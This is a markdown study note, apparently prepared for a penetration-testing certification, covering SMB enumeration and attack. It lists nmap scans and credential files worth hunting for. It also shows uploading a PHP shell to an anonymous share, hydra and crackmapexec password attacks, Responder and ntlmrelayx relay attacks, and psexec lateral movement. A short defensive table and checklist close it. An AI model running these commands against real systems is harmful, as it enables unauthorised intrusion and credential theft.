```markdown
---
tags:
  - cpts
  - penetration-testing
  - smb-enumeration
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# SMB (Server Message Block) Enumeration

> **🎯 Objective:** Understand and perform comprehensive enumeration of SMB services to identify vulnerabilities.

---

## 📋 Overview

SMB is a protocol used for file sharing, printer access, and network resource management. This section covers the characteristics, configurations, and security issues related to SMB.

**Key Concepts:**
- SMB Characteristics
- Common Configurations
- Enumeration Techniques
- Security Issues
- Attack Vectors
- Vulnerabilities

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
sudo nmap -sV -sC -p139,445 target_ip
```

### Service-Specific Enumeration
```bash
sudo nmap -p445 --script smb-enum-domains.nse,smb-enum-groups.nse,smb-enum-processes.nse,smb-enum-sessions.nse,smb-enum-shares.nse,smb-enum-users.nse target_ip
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Anonymous access enabled | Unauthorized share access and information disclosure | High |
| Weak authentication mechanisms | Credential-based attacks leading to account compromise | Medium |
| Excessive share permissions | Unauthorized file access/modification | High |
| Information disclosure through shares | Sensitive data exposure | High |

### Misconfiguration Checklist
- [ ] Disable anonymous access
- [ ] Restrict default credentials
- [ ] Implement strong authentication mechanisms
- [ ] Use least privilege for share permissions

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Share Exploitation
```bash
smbclient //target_ip/webshare -N
smb: \> put shell.php
```

### Attack Vector 2: Password Attacks
```bash
hydra -l user -P passwords.txt smb://target_ip
crackmapexec smb target_ip -u users.txt -p 'Password123!'
```

### Attack Vector 3: Relay Attacks
```bash
responder -I eth0 -A
ntlmrelayx.py -tf targets.txt -smb2support
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
crackmapexec smb target_ip -u '' -p '' --privileges
```

### Persistence & Lateral Movement
```bash
crackmapexec smb target_ip -u '' -p '' --psexec
```

---

## 🗺️ Exam Mental Model

```text
SMB Enumeration -> Initial Reconnaissance -> Service-Specific Enumeration -> Vulnerability Identification -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] SMB Rule of Thumb
> Always check for anonymous access and weak authentication mechanisms.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Anonymous Access | Null session connections | Disable anonymous access |
| Weak Authentication | Password spraying, brute force | Implement strong authentication mechanisms |
| Excessive Permissions | Permission enumeration | Use least privilege for share permissions |
| Information Disclosure | Share browsing, file enumeration | Restrict share visibility |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. SMB is vulnerable to anonymous access and weak authentication.
> 2. Enumerate shares and check permissions thoroughly.
> 3. Use tools like smbmap, crackmapexec, and enum4linux for comprehensive enumeration.

---

## 🔗 Related Topics

- [[SMB Vulnerabilities]]
- [[Network Scanning Techniques]]
- [[Authentication Mechanisms]]

---

## 🧪 Practice

- [ ] HTB Room: {{HTB_ROOM}}
- [ ] CTF Challenge: {{CTF_CHALLENGE}}
- [ ] Reproduce exploit manually without tools
```